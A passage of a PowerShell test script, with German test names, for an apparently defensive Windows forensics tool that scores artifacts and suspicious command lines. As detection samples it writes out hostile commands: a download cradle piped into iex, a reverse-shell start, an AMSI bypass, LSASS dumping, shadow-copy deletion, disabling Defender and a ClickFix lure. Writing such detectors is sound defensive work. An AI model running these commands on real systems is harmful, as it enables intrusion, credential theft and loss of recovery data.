                (New-B3nArtifact -Check 'Service' -Category Persistence -Title 'installiert' -Name 'AnyDesk' -Path "$env:ProgramFiles\AnyDesk\AnyDesk.exe")
                (New-B3nArtifact -Check 'BAM' -Category Execution -Title 'portabel' -Name 'AnyDesk.exe' -Time $win -Path 'C:\Users\bob\Downloads\AnyDesk.exe')
                (New-B3nArtifact -Check 'RemoteSession' -Category System -Title 'im Zeitraum' -Name 'AnyDesk' -Time $win -CommandLine 'a' -Flags 'RemoteIncoming')
                (New-B3nArtifact -Check 'RemoteSession' -Category System -Title 'alt' -Name 'AnyDesk' -Time $now.AddDays(-100) -CommandLine 'b' -Flags 'RemoteIncoming')) }
        $r = @{}; foreach ($f in (Invoke-B3nAnalysis -Collection $rc).Findings) { $r[$f.Title] = $f }
        $r['installiert'].Severity -eq 'Info' -and $r['installiert'].Score -gt 0 -and $r['portabel'].Severity -eq 'Verdaechtig' -and
        $r['im Zeitraum'].Severity -eq 'Verdaechtig' -and $r['alt'].Severity -eq 'Info'
    }
    Assert-B3n 'IOC-Domains: Cache, Sysmon und URL treffen, Aehnliches nicht; ohne Liste keine Funde' {
        $f = Join-Path $tmp 'ioc-domains.txt'
        "# Kommentar`nevil.example;Testfamilie`n203.0.113.9`nkein eintrag" | Set-Content -LiteralPath $f -Encoding UTF8
        $dc = [pscustomobject]@{ Meta = $coll.Meta; Target = [pscustomobject]@{ Defined = $false; Paths = @(); Names = @(); Sha256 = @(); Sha1 = @() }; Environment = $null; Users = @($me); Coverage = @(); Log = @()
            NetCache = @([pscustomobject]@{ Host = 'cdn.evil.example'; Address = '198.51.100.1'; Source = 'DNS-Cache' }
                [pscustomobject]@{ Host = 'notevil.example'; Address = '198.51.100.2'; Source = 'DNS-Cache' }
                [pscustomobject]@{ Host = ''; Address = '203.0.113.9'; Source = 'Verbindung' })
            Artifacts = @((New-B3nArtifact -Check 'Sysmon22' -Category System -Title 'sysmon' -Name 'q' -Details @{ QueryName = 'x.test'; QueryResults = '::ffff:203.0.113.9;' })
                (New-B3nArtifact -Check 'BrowserDownload' -Category Execution -Title 'url' -Name 'u' -Urls @('https://evil.example/a.zip'))) }
        $r = @((Invoke-B3nAnalysis -Collection $dc -IocDomainFile $f).Findings)
        $krit = @($r | Where-Object Severity -eq 'Kritisch').Count   # vor dem zweiten Lauf: der bewertet dieselben Objekte neu
        $none = @((Invoke-B3nAnalysis -Collection $dc -IocDomainFile "$f.fehlt").Findings)
        $r.Count -eq 4 -and $krit -eq 4 -and $none.Count -eq 2
    }
    Assert-B3n 'Zertifikat-Blob: DER und privater Schluessel, kaputte Daten => nichts' {
        $blob = [byte[]]([BitConverter]::GetBytes(2) + [BitConverter]::GetBytes(1) + [BitConverter]::GetBytes(1) + 7 +
            [BitConverter]::GetBytes(32) + [BitConverter]::GetBytes(1) + [BitConverter]::GetBytes(3) + 1 + 2 + 3)
        $r = ConvertFrom-B3nCertBlob $blob
        $r.HasPrivateKey -and ($r.Der -join ',') -eq '1,2,3' -and $null -eq (ConvertFrom-B3nCertBlob ([byte[]](1, 2, 3))) -and $null -eq (ConvertFrom-B3nCertBlob $null)
    }
    Assert-B3n 'Ransomware: Notizen und angehaengte Endungen, Alltagsnamen nicht' {
        'HOW_TO_DECRYPT.txt', 'RESTORE-MY-FILES.hta', '!!!READ_ME!!!.txt', 'your files are encrypted.html' | ForEach-Object { if ($_ -notmatch $script:B3nRansomNoteRegex) { throw "nicht erkannt: $_" } }
        'readme.txt', 'README.html', 'decrypt.py', 'Rechnung.pdf' | ForEach-Object { if ($_ -match $script:B3nRansomNoteRegex) { throw "Fehlalarm: $_" } }
        (Get-B3nAppendedExtension 'bericht.docx.lockbit') -eq 'lockbit' -and -not (Get-B3nAppendedExtension 'bericht.docx.bak') -and -not (Get-B3nAppendedExtension 'foto.v2.jpg')
    }
    Assert-B3n 'Ransomware-Suche: ab Schwelle ein Fund je Endung' {
        $p = Join-Path $tmp 'ransomuser'; $docs = Join-Path $p 'Documents'; $null = New-Item -ItemType Directory -Path $docs -Force
        1..3 | ForEach-Object { Set-Content -LiteralPath (Join-Path $docs "a$_.docx.zzz") -Value 'x' }
        Set-Content -LiteralPath (Join-Path $docs 'how_to_decrypt.txt') -Value 'x'
        $old = $script:B3nUsers
        try {
            $script:B3nUsers = @([pscustomobject]@{ User = 'PC\t'; ProfilePath = $p; IsSystem = $false })
            $r = @(Get-B3nRansomTraces -MinSameExtension 3 | Where-Object Category -eq 'FileSystem')
            $none = @(Get-B3nRansomTraces -MinSameExtension 4 | Where-Object { @($_.Flags) -contains 'RansomExtensions' })
        }
        finally { $script:B3nUsers = $old }
        $r.Count -eq 2 -and $none.Count -eq 0
    }
    Assert-B3n 'Treiberliste: schaedlich => Kritisch, angreifbar => Verdaechtig; Update behaelt eigene Zeilen' {
        $json = Join-Path $tmp 'drv.json'; $list = Join-Path $tmp 'ioc-drivers.txt'
        "[{`"Category`":`"malicious`",`"Tags`":[`"bad.sys`"],`"KnownVulnerableSamples`":[{`"SHA256`":`"$('c' * 64)`"}]},{`"Category`":`"vulnerable driver`",`"Tags`":[`"old.sys`"],`"KnownVulnerableSamples`":[{`"SHA256`":`"$('d' * 64)`"}]}]" | Set-Content -LiteralPath $json
        "$('e' * 64);eigener;malicious" | Set-Content -LiteralPath $list
        & (Join-Path $root 'tools\Update-Drivers.ps1') -JsonPath $json -ListFile $list -MinHashes 2 6>$null
        $m = Import-B3nIocDrivers $list
        $dc = [pscustomobject]@{ Meta = $coll.Meta; Target = [pscustomobject]@{ Defined = $false; Paths = @(); Names = @(); Sha256 = @(); Sha1 = @() }; Environment = $null; Users = @($me); Coverage = @(); Log = @(); Artifacts = @(
                (New-B3nArtifact -Check 'Driver' -Category Persistence -Title 'bad' -Name 'bad' -Sha256 ('C' * 64))
                (New-B3nArtifact -Check 'Driver' -Category Persistence -Title 'old' -Name 'old' -Sha256 ('D' * 64))) }
        $r = @{}; foreach ($f in (Invoke-B3nAnalysis -Collection $dc -IocDriverFile $list).Findings) { $r[$f.Title] = $f.Severity }
        $m.Count -eq 3 -and $r['bad'] -eq 'Kritisch' -and $r['old'] -eq 'Verdaechtig'
    }
    Assert-B3n 'Zugangsdaten: nur Hostnamen, keine Pfade oder Benutzer' {
        $h = @(Get-B3nLoginHosts @('https://user:pw@Shop.example/login?x=1', 'https://shop.example/', 'http://bank.example:8080/a', 'kein url', ''))
        ($h -join ',') -eq 'bank.example,shop.example'
    }
    Assert-B3n 'Baseline: Bekanntes abgestuft, Neues und Geaendertes markiert, Kritisches und Ereignisse bleiben' {
        $mk = {
            param($extra)
            [pscustomobject]@{ Meta = $coll.Meta; Target = [pscustomobject]@{ Defined = $false; Paths = @(); Names = @(); Sha256 = @(); Sha1 = @() }; Environment = $null; Users = @($me); Coverage = @(); Log = @(); Artifacts = @(
                    (New-B3nArtifact -Check 'RunKey' -Category Persistence -Title 'bekannt' -Name 'a' -CommandLine 'a' -Flags 'LogonScriptEnv')
                    (New-B3nArtifact -Check 'IFEO' -Category Persistence -Title 'kritisch' -Name 'b' -CommandLine 'b' -Flags 'IFEOAccessibility')
                    (New-B3nArtifact -Check 'Event4624' -Category System -Title 'anmeldung' -Name 'c' -Flags 'LogonFromPublicIp')
                    (New-B3nArtifact -Check 'RunKey' -Category Persistence -Title 'getauscht' -Name 'd' -CommandLine 'd' -Flags 'LogonScriptEnv' -Sha256 $extra)) }
        }
        $first = & $mk ('1' * 64)
        $file = Join-Path $tmp 'baseline.json'
        Export-B3nJson -Collection $first -Analysis (Invoke-B3nAnalysis -Collection $first) -Path $file
        $r = @((Invoke-B3nAnalysis -Collection (& $mk ('2' * 64)) -BaselineFile $file).Findings)
        $by = @{}; foreach ($f in $r) { $by[$f.Title] = $f.Severity }
        $by['bekannt'] -eq 'Info' -and $by['kritisch'] -eq 'Kritisch' -and $by['anmeldung'] -eq 'Verdaechtig' -and $by['NEU: getauscht'] -eq 'Verdaechtig'
    }
    # Jede Muster-ID braucht ein Positivbeispiel (neue Muster ohne Test lassen diesen Test scheitern).
    # Signaturbegriffe zusammengesetzt, damit AMSI dieses Testskript nicht selbst blockiert.
    $patternSamples = @{
        EncodedCommand = 'powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA'; FromBase64 = '[Convert]::' + 'FromBase64String($x)'
        DownloadCradle = "iwr('http://10.2.0.5/p.ps1')|" + 'iex'; ReverseShell = '$c = New-Object System.Net.Sockets.' + 'TCPClient("1.2.3.4",87);$s = $c.GetStream()'
        OffensiveTool = 'Invoke-' + 'ConPtyShell -RemoteIp 1.2.3.4'; Iex = 'i' + 'ex $code'; Download = '(New-Object Net.WebClient).Download' + 'File($u,$p)'
        CertutilDecode = 'certutil -decode a.txt a.exe'; HiddenWindow = 'powershell -w hidden -File a.ps1'; ExecBypass = 'powershell -ep bypass -File a.ps1'
        ScriptProtocol = 'mshta java' + 'script:close()'; Squiblydoo = 'regsvr32 /s /n /u /i:http://x/a.sct ' + 'scrobj.dll'; MshtaUrl = 'mshta https://evil.example/a.hta'
        UncIp = '\\10.1.2.3\share\a.exe'; UrlIp = 'http://10.1.2.3/a'; AmsiBypass = 'System.Management.Automation.' + 'Amsi' + 'Utils'
        DefenderTamper = 'Set-Mp' + 'Preference -DisableRealtimeMonitoring $true'; RecoveryDelete = 'vssadmin delete shadows /all /quiet'
        Reflection = '[System.Reflection.Assembly]::' + 'Load($b)'; CharObfuscation = '[char]105+[char]101'; LoadExtension = 'chrome.exe --load-extension=C:\x'
        UserAdd = 'net user helper P4ss /add'; TaskCreate = 'schtasks /create /tn x /tr a.exe'; RunKeyAdd = 'reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v x /d a.exe'
        HiddenAttrib = 'attrib +h +s a.exe'; CredDump = 'rundll32 ' + 'comsvcs.dll, Mini' + 'Dump 624 l.dmp full'; LogClear = 'wevtutil cl Security'
        FirewallOff = 'netsh advfirewall set allprofiles state off'; ServiceCreate = 'sc.exe create x binPath= C:\a.exe'; WmiProcess = 'wmic process call create calc.exe'
        WmiSubscription = 'CommandLine' + 'EventConsumer'; Tunnel = 'ngrok tcp 3389'; ShellcodeApi = 'Add-Type -TypeDefinition $s; [DllImport("k32")] Virtual' + 'Alloc'
        DefenderExclusionLoader = 'Add-Mp' + 'Preference -ExclusionProcess pythonw.exe'; PsDowngradeCmd = 'powershell.exe -version 2 -c x'; ClickFixLure = 'powershell -c "x" # I am not a robot - reCAPTCHA Verification ID: 4821'
    }
    Assert-B3n 'Muster: jede ID hat ein Positivbeispiel und trifft es' {
        $missing = @($script:B3nSuspiciousPatterns | Where-Object { -not $patternSamples.ContainsKey($_.Id) -or $patternSamples[$_.Id] -notmatch $_.Regex } | ForEach-Object { $_.Id })
        if ($missing.Count) { Write-Host "    ohne/falsches Beispiel: $($missing -join ', ')" }
        $missing.Count -eq 0
    }
    Assert-B3n 'Muster: Alltagsbefehle loesen kein eigenstaendiges Merkmal (>= 25) aus' {
        $benign = @('"C:\Program Files\Vendor\app.exe" /background', 'sc.exe query Spooler', 'Invoke-WebRequest https://example.org/a.zip -OutFile a.zip',
            'powershell.exe -NoProfile -File C:\Scripts\backup.ps1', 'git commit -m "fix #12 captcha layout"', 'schtasks /query /fo LIST', 'netsh advfirewall show allprofiles',
            'wevtutil qe Security /c:5', 'ssh user@host', 'reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run', 'net user', 'attrib -h a.txt', 'cloudflared --version')
        $hits = @($benign | Where-Object { @(Get-B3nPatternHits $_ | Where-Object { $_.Points -ge 25 }).Count })
        if ($hits.Count) { Write-Host "    Fehlalarm: $($hits -join ' | ')" }
        $hits.Count -eq 0
    }
    Assert-B3n 'ClickFix: Win+R mit Interpreter + URL wird markiert, normale Eingaben nicht' {
        (Get-B3nRunDialogFlags 'powershell -w h -c "iwr https://x.example/a|iex"') -eq 'RunDialogInterpreterUrl' -and
        (Get-B3nRunDialogFlags 'mshta https://x.example/v') -eq 'RunDialogInterpreterUrl' -and
        $null -eq (Get-B3nRunDialogFlags 'notepad') -and $null -eq (Get-B3nRunDialogFlags 'https://intranet.example') -and $null -eq (Get-B3nRunDialogFlags 'cmd')
    }
    Assert-B3n 'YARA-Ausgabe: Regeln je Datei, Pfade mit Leerzeichen, Duplikate entfernt' {
        $m = ConvertFrom-B3nYaraOutput @('Mal_Test C:\Users\bob\App Data\x.exe', 'Other_Rule C:\Users\bob\App Data\x.exe', 'Mal_Test C:\Users\bob\App Data\x.exe', 'error scanning y')
        $m.Count -eq 2 -and @($m['c:\users\bob\app data\x.exe']).Count -eq 2
    }
    Assert-B3n 'YARA-Aufruf: Ausgabe eines (simulierten) yara64 wird je Datei zugeordnet' {
        $fake = Join-Path $env:TEMP "b3n_fakeyara_$PID.cmd"
        '@echo Fake_Rule C:\x\a b.exe' | Set-Content -LiteralPath $fake -Encoding ASCII
        try { $m = Invoke-B3nYaraScan -Exe $fake -Rules @('r.yar') -Paths @('C:\x\a b.exe') } finally { Remove-Item -LiteralPath $fake -Force }
        @($m['c:\x\a b.exe']) -contains 'Fake_Rule' -and (Invoke-B3nYaraScan -Exe $fake -Rules @('r.yar') -Paths @()).Count -eq 0
    }
    Assert-B3n 'YARA echt (nur wenn tools\yara64.exe vorhanden): mitgelieferte Regeln laden, Testmarker wird gefunden' {
        $yx = Join-Path $root 'tools\yara64.exe'
        if (-not (Test-Path -LiteralPath $yx)) { return $true }
        $d = Join-Path $env:TEMP "b3n_yreal_$PID"; New-Item -ItemType Directory $d -Force | Out-Null
        try {
            'rule B3n_Testmarker { strings: $a = "B3N_YARA_TESTMARKER_42" condition: $a }' | Set-Content (Join-Path $d 't.yar') -Encoding ASCII
            'x B3N_YARA_TESTMARKER_42' | Set-Content (Join-Path $d 'probe a.txt') -Encoding ASCII
            $rules = @((Join-Path $d 't.yar')) + @(Get-ChildItem -LiteralPath (Join-Path $root 'config\yara') -Recurse -File | Where-Object { $_.Extension -in '.yar', '.yara' } | ForEach-Object { $_.FullName })
            $m = Invoke-B3nYaraScan -Exe $yx -Rules $rules -Paths @((Join-Path $d 'probe a.txt'), "$env:SystemRoot\System32\notepad.exe")
            $m.Count -eq 1 -and @($m[(Join-Path $d 'probe a.txt').ToLowerInvariant()]) -contains 'B3n_Testmarker'
        }
        finally { Remove-Item $d -Recurse -Force }
    }
    Assert-B3n 'IOC-Import: MalwareBazaar-CSV und Hashliste, ohne Duplikate' {
        $d = Join-Path $env:TEMP "b3n_iocimp_$PID"; New-Item -ItemType Directory $d -Force | Out-Null
        try {
            $ioc = Join-Path $d 'ioc.txt'; "# Kopf`n$('C' * 64);alt" | Set-Content $ioc -Encoding UTF8
            @('################', '# "first_seen_utc","sha256_hash","md5_hash","signature"', ('"2026-01-01 00:00:00", "{0}", "x", "AgentTesla"' -f ('D' * 64)), ('"2026-01-01", "{0}", "x", "n/a"' -f ('C' * 64))) | Set-Content (Join-Path $d 'mb.csv') -Encoding UTF8
            "$('e' * 64)`n$('e' * 64)" | Set-Content (Join-Path $d 'list.txt') -Encoding UTF8
            & (Join-Path $root 'tools\Import-B3nIoc.ps1') -Path (Join-Path $d 'mb.csv') -IocFile $ioc 6>$null
            & (Join-Path $root 'tools\Import-B3nIoc.ps1') -Path (Join-Path $d 'list.txt') -Label 'Fall42' -IocFile $ioc 6>$null
            $m = Import-B3nIocHashes $ioc
            $m.Count -eq 3 -and $m[('D' * 64)] -eq 'AgentTesla' -and $m[('E' * 64)] -eq 'Fall42' -and $m[('C' * 64)] -eq 'alt'
        }
        finally { Remove-Item $d -Recurse -Force }
    }
    Assert-B3n 'DLL-Sideloading: Systemname/fremder Name neben signierter EXE, ohne EXE kein Flag' {
        $d = Join-Path $env:TEMP "b3n_sl_$PID"; New-Item -ItemType Directory $d -Force | Out-Null
        try {
            $pe = [byte[]](@(0x4D, 0x5A) + (,0 * 510))
            [IO.File]::WriteAllBytes((Join-Path $d 'version.dll'), $pe); [IO.File]::WriteAllBytes((Join-Path $d 'helper.dll'), $pe)
            $noExe = Get-B3nSideloadFlag (Get-B3nFileInfo (Join-Path $d 'version.dll'))
            Copy-Item "$env:SystemRoot\System32\notepad.exe" $d
            $sys = Get-B3nSideloadFlag (Get-B3nFileInfo (Join-Path $d 'version.dll'))
            $other = Get-B3nSideloadFlag (Get-B3nFileInfo (Join-Path $d 'helper.dll'))
            if ((Get-B3nFileInfo (Join-Path $d 'notepad.exe')).SigStatus -ne 'Valid') { return $true }  # Katalogsignatur nicht pruefbar (z. B. CI-Image)
            $null -eq $noExe -and $sys -eq 'DllSideloadSystemName' -and $other -eq 'DllNextToSignedExe'
        }
        finally { Remove-Item $d -Recurse -Force }
    }
    Assert-B3n 'Sysmon 8/10: Flags fuer Injektion und LSASS-Zugriff sind bewertet' {
        $script:B3nFlagRules['RemoteThreadInjection'][0] -ge 25 -and $script:B3nFlagRules['LsassAccess'][0] -ge 60
    }
    Assert-B3n 'Oeffentliche IP: privat/Loopback/CGNAT/Link-Local/ULA nein, Internet ja' {
        -not (@('10.1.2.3', '172.20.0.1', '192.168.1.5', '127.0.0.1', '100.100.1.1', '169.254.1.1', '::1', 'fe80::1', 'fd00::1', '::ffff:192.168.1.5', '-', '') | Where-Object { Test-B3nPublicIp $_ }) -and
        (Test-B3nPublicIp '203.0.113.7') -and (Test-B3nPublicIp '2001:db8::1') -and (Test-B3nPublicIp '::ffff:8.8.8.8')
    }
    Assert-B3n 'Ereignis-XPath: IDs, Zeitfenster (UTC) und EventData-Filter' {
        $xp = Get-B3nEventXPath -Id 4624, 4625 -DataXPath "Data[@Name='LogonType']='10'"
        $xp -like "*[[]System[[](EventID=4624 or EventID=4625) and TimeCreated[[]@SystemTime>='*Z' and @SystemTime<='*Z']] and EventData[[]Data[[]@Name='LogonType']='10']]" -and
        (Get-B3nEventXPath -Id 1 -DataXPath 'x' -AllTime) -eq '*[System[(EventID=1)] and EventData[x]]'
    }
    Assert-B3n 'Anmeldungen: Brute Force mit Erfolg/RDP-Tunnel => Kritisch, RDP aus dem LAN => Info, Rauschen gefiltert, admin$ bleibt' {
        $ev = { param($id, $min, $ip, $user, $type, $dom = 'CORP') [pscustomobject]@{ Id = $id; TimeUtc = $win.AddMinutes($min); Data = @{ IpAddress = $ip; TargetUserName = $user; TargetDomainName = $dom; LogonType = "$type"; AuthenticationPackageName = 'NTLM'; WorkstationName = 'X' } } }
        $recs = @(
            (1..30 | ForEach-Object { & $ev 4625 $_ '203.0.113.7' @('admin', 'administrator', 'test')[$_ % 3] 3 })
            (& $ev 4624 40 '203.0.113.7' 'admin' 10 'PC01')
            (& $ev 4624 41 '192.168.1.20' 'bob' 10); (& $ev 4624 42 '192.168.1.20' 'bob' 10)
            (& $ev 4624 43 '192.168.1.30' 'Administrator' 3 'PC01')
            (1..5 | ForEach-Object { & $ev 4625 $_ '192.168.1.40' 'bob' 3 })
            (& $ev 4624 44 '-' 'bob' 3); (& $ev 4624 45 '192.168.1.50' 'PC02$' 3); (& $ev 4624 46 '10.0.0.1' 'ANONYMOUS LOGON' 3); (& $ev 4624 48 '::1' 'bob' 3)
            (& $ev 4624 47 '127.0.0.1' 'bob' 10); (& $ev 4624 49 '192.168.1.60' 'admin$' 3 'PC01')
        )
        $arts = @(ConvertTo-B3nLogonArtifacts -Records $recs -ComputerName 'PC01')
        $collL = [pscustomobject]@{ Meta = $coll.Meta; Target = [pscustomobject]@{ Defined = $false; Paths = @(); Names = @(); Sha256 = @(); Sha1 = @() }; Environment = $null; Users = @($me); Artifacts = $arts; Coverage = @(); Log = @() }
        $byL = @{}; foreach ($f in (Invoke-B3nAnalysis -Collection $collL -Allowlist $allow).Findings) { $byL[$f.Title] = $f }
        $bf = $byL['Fehlgeschlagene Anmeldungen von 203.0.113.7: 30x (3 Konto/Konten)']; $hit = $byL['RDP-Anmeldung: PC01\admin von 203.0.113.7 (1x)']
        $lan = $byL['RDP-Anmeldung: CORP\bob von 192.168.1.20 (2x)']; $loc = $byL['Netzwerk-Anmeldung: PC01\Administrator von 192.168.1.30 (1x)']
        $tun = $byL['RDP-Anmeldung: CORP\bob von 127.0.0.1 (1x)']; $dol = $byL['Netzwerk-Anmeldung: PC01\admin$ von 192.168.1.60 (1x)']
        $arts.Count -eq 6 -and $tun.Severity -eq 'Kritisch' -and @($tun.Flags) -contains 'RdpLogonViaLoopback' -and @($dol.Flags) -contains 'LocalUserDollar' -and $bf.Severity -eq 'Verdaechtig' -and $hit.Severity -eq 'Kritisch' -and @($hit.Flags) -contains 'LogonAfterBruteForce' -and
        $lan.Severity -eq 'Info' -and @($loc.Flags) -contains 'NetworkLogonLocalAccount' -and $loc.Severity -eq 'Info'
    }
    Assert-B3n 'Eigener Aufruf: kein Dateibezug, aber nicht verworfen; VT-Schluessel geschwaerzt' {
        $own = 'powershell.exe -File "C:\Program Files\CleanerFish\CleanerFish.ps1" -TargetFileName rechnung.pdf.exe -VirusTotalApiKey abc123'
        $other = 'powershell.exe -File C:\x\run.ps1 -TargetFileName rechnung.pdf.exe'
        $t = [pscustomobject]@{ Defined = $true; Paths = @(); Names = @('rechnung.pdf.exe'); Sha256 = @(); Sha1 = @() }
        $aOwn = New-B3nArtifact -Check T -Category Execution -CommandLine $own -Details @{ ParentCommandLine = "x -VirusTotalApiKey abc123" }
        $aOther = New-B3nArtifact -Check T -Category Execution -CommandLine $other
        $aFake = New-B3nArtifact -Check T -Category Execution -Path 'C:\Users\bob\AppData\x.exe' -CommandLine $own
        $aPath = New-B3nArtifact -Check T -Category Execution -Path "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe" -CommandLine $own
        $tP = [pscustomobject]@{ Defined = $true; Paths = @("$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe".ToLowerInvariant()); Names = @(); Sha256 = @(); Sha1 = @() }
        if (@($aFake.Flags) -contains 'SelfInvocation' -or -not (@($aPath.Flags) -contains 'SelfInvocation') -or (Get-B3nArtifactTargetMatch -Artifact $aPath -Target $tP) -ne 'Path') { return $false }
        $script:B3nSecrets = @('geheimer-schluessel-123')
        $lit = Hide-B3nSecret 'Key geheimer-schluessel-123 im Text'
        $script:B3nSecrets = @()
        (Test-B3nSelfCommand $own) -and (Test-B3nSelfCommand '.\CleanerFish.ps1 -AlertTime x') -and -not (Test-B3nSelfCommand 'powershell -File C:\x\NotCleanerFish.ps1') -and
        (Test-B3nKeepProcess 'C:\Users\bob\AppData\CleanerFish.exe' $own '') -and @($aOwn.Flags) -contains 'SelfInvocation' -and
        $null -eq (Get-B3nArtifactTargetMatch -Artifact $aOwn -Target $t) -and $null -ne (Get-B3nArtifactTargetMatch -Artifact $aOther -Target $t) -and
        $aOwn.CommandLine -notmatch 'abc123' -and $aOwn.Details['ParentCommandLine'] -notmatch 'abc123' -and $lit -eq 'Key [entfernt] im Text' -and
        (Hide-B3nSecret "x -VirusTotalA 'k e y'") -eq 'x -VirusTotalA [entfernt]' -and (Hide-B3nSecret 'x -VirusTotalMaxLookups 5') -eq 'x -VirusTotalMaxLookups 5'
    }
    Assert-B3n 'Sysmon-Konfiguration: gueltiges XML, SHA256, alle von CleanerFish gelesenen Ereignistypen' {
        $sx = [xml][IO.File]::ReadAllText((Join-Path $root 'config\sysmon.xml'))
        $types = @($sx.Sysmon.EventFiltering.RuleGroup | ForEach-Object { $_.ChildNodes | Where-Object { $_.NodeType -eq 'Element' } | ForEach-Object { $_.LocalName } })
        $sx.Sysmon.HashAlgorithms -match 'SHA256' -and
        -not (@('ProcessCreate', 'NetworkConnect', 'CreateRemoteThread', 'ProcessAccess', 'FileCreate', 'RegistryEvent', 'FileCreateStreamHash', 'DnsQuery') | Where-Object { $types -notcontains $_ })
    }
    Assert-B3n 'Nicht lesbarer Ordner => Hinweis + Partial; fehlender Ordner => still' {
        $saved = $script:B3nCheckState
        $d = Join-Path $tmp 'gesperrt'; $null = New-Item -ItemType Directory -Path $d
        try {
            $script:B3nCheckState = @{ Status = 'OK'; Notes = New-Object System.Collections.Generic.List[string] }
            $null = @(Get-B3nChildItem -LiteralPath (Join-Path $tmp 'gibtesnicht') -File)
            $quiet = $script:B3nCheckState.Status -eq 'OK' -and $script:B3nCheckState.Notes.Count -eq 0
            $acl = Get-Acl -LiteralPath $d; $acl.SetAccessRuleProtection($true, $false)
            foreach ($r in @($acl.Access)) { $null = $acl.RemoveAccessRule($r) }
            Set-Acl -LiteralPath $d -AclObject $acl    # leere DACL: niemand darf auflisten (Besitzer kann sie zuruecksetzen)
            $null = @(Get-B3nChildItem -LiteralPath $d -File)
            $loud = $script:B3nCheckState.Status -eq 'Partial' -and @($script:B3nCheckState.Notes | Where-Object { $_ -like '*nicht lesbar*' }).Count -eq 1
            $script:B3nCheckState = $null; Add-B3nCheckNote -Partial 'ausserhalb'   # darf nicht werfen
            $quiet -and $loud
        }
        finally {
            $null = & icacls.exe $d /reset   # Set-Acl stellt die geerbten Rechte nicht wieder her; icacls darf der Besitzer
            Remove-Item -LiteralPath $d -Recurse -Force -ErrorAction Stop
            $script:B3nCheckState = $saved
        }
    }
    Assert-B3n 'Ablageorte: Public/AppData-Wurzel = Drop, Herstellerordner = keiner, Downloads = Staging' {
        (Get-B3nDropZone 'C:\Users\Public\a.exe') -eq 'Drop' -and (Get-B3nDropZone 'C:\Users\bob\AppData\Roaming\x.exe') -eq 'Drop' -and
        $null -eq (Get-B3nDropZone 'C:\Users\bob\AppData\Roaming\Vendor\x.exe') -and (Get-B3nDropZone 'C:\Users\bob\Downloads\setup.exe') -eq 'Staging'
    }
    $fiApp = [pscustomobject]@{ Path = 'C:\Users\bob\AppData\Local\Programs\Tool\tool.exe'; Exists = $true; Size = 1; Sha256 = ('C' * 64); Sha1 = $null; IsPE = $true; SigStatus = 'NotSigned'
        Signer = $null; SignerOrg = $null; ZoneId = $null; HostUrl = $null; Streams = @(); Hidden = $false; Error = $null }
    $psExe = "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe"
    $arts2 = @(
        (New-B3nArtifact -Check 'Prefetch' -Category Execution -Title 'Prefetch: TOOL.EXE' -Name 'TOOL.EXE' -Time $win -Path $fiApp.Path -FileInfo $fiApp)
        (New-B3nArtifact -Check 'RunKey' -Category Persistence -Title 'Run-Eintrag: tool' -Name 'tool' -Time $win -Path $fiApp.Path -CommandLine $fiApp.Path -FileInfo $fiApp)
        (1..3 | ForEach-Object { New-B3nArtifact -Check 'PS400' -Category Execution -Title 'PowerShell-Start' -Time $win.AddMinutes($_) -Path $psExe -CommandLine "$psExe -ExecutionPolicy Bypass -WindowStyle Hidden -File C:\Users\bob\x.ps1" })
    )
    $coll2 = [pscustomobject]@{ Meta = $coll.Meta; Target = [pscustomobject]@{ Defined = $false; Paths = @(); Names = @(); Sha256 = @(); Sha1 = @() }; Environment = $null; Users = @($me); Artifacts = $arts2; Coverage = @(); Log = @() }
    $an2 = Invoke-B3nAnalysis -Collection $coll2 -Allowlist $allow
    $by2 = @{}; foreach ($f in $an2.Findings) { $by2[($f.Title -replace ' \[\d+x\]$', '')] = $f }
    Assert-B3n 'Nur schwache Merkmale (Benutzerpfad + unsigniert + Zeitraum) => Info, gedeckelt auf 20' {
        $f = $by2['Prefetch: TOOL.EXE']; $f.Severity -eq 'Info' -and $f.Score -le 20 -and @($f.Reasons | Where-Object { $_.Kind -eq 'Cap' }).Count -eq 1
    }
    Assert-B3n 'Autostart einer unsignierten Datei im Profil bleibt Verdaechtig' { $by2['Run-Eintrag: tool'].Severity -eq 'Verdaechtig' }
    Assert-B3n 'Identische Funde werden zusammengefasst (3 PowerShell-Starts => 1, Bypass/Hidden nur schwach)' {
        $f = $by2['PowerShell-Start']; @($an2.Findings).Count -eq 3 -and $f.Occurrences -eq 3 -and @($f.ExtraTimes).Count -eq 2 -and $f.Severity -eq 'Info'
    }

    # KT14WKS03: Aufgabe startet mitgebrachte pythonw.exe-Kopie mit .py aus AppData; Defender-Ausnahme fuer pythonw per Befehl.
    $kt = 'C:\Users\x\AppData\Local'
    $fiPy = [pscustomobject]@{ Path = "$kt\PyCore\pythonw.exe"; Exists = $true; Size = 1; Sha256 = ('D' * 64); Sha1 = $null; IsPE = $true; SigStatus = 'Valid'
        Signer = 'CN=Python Software Foundation'; SignerOrg = 'Python Software Foundation'; ZoneId = $null; HostUrl = $null; Streams = @(); Hidden = $false; Error = $null }
    $fiWp = [pscustomobject]@{ Path = "$kt\Microsoft\Windows\StateCache\wp.py"; Exists = $true; Size = 1; Sha256 = ('E' * 64); Sha1 = $null; IsPE = $false; SigStatus = 'NotSigned'
        Signer = $null; SignerOrg = $null; ZoneId = $null; HostUrl = $null; Streams = @(); Hidden = $false; Error = $null }
    $coll3 = [pscustomobject]@{ Meta = $coll.Meta; Target = $coll2.Target; Environment = $null; Users = @($me); Coverage = @(); Log = @(); Artifacts = @(
            (New-B3nArtifact -Check 'ScheduledTask' -Category Persistence -Title 'Geplante Aufgabe: \StateCache' -Name '\StateCache' -Path $fiPy.Path `
                -CommandLine "$($fiPy.Path) $($fiWp.Path)" -FileInfo $fiPy -ArgFiles @($fiWp))
            (New-B3nArtifact -Check 'RunKey' -Category Persistence -Title 'Run-Eintrag: echtes Python' -Name 'py' -Path "$kt\Programs\Python\Python312\pythonw.exe" `
                -CommandLine "$kt\Programs\Python\Python312\pythonw.exe")
            (New-B3nArtifact -Check 'PSHistory' -Category Execution -Title 'PowerShell-History: Defender-Ausnahme' -Name 'ConsoleHost_history.txt' -Path $psExe `
                -CommandLine ('Add-Mp' + 'Preference -ExclusionProcess pythonw.exe -Force'))
        ) }
    $an3 = Invoke-B3nAnalysis -Collection $coll3 -Allowlist $allow
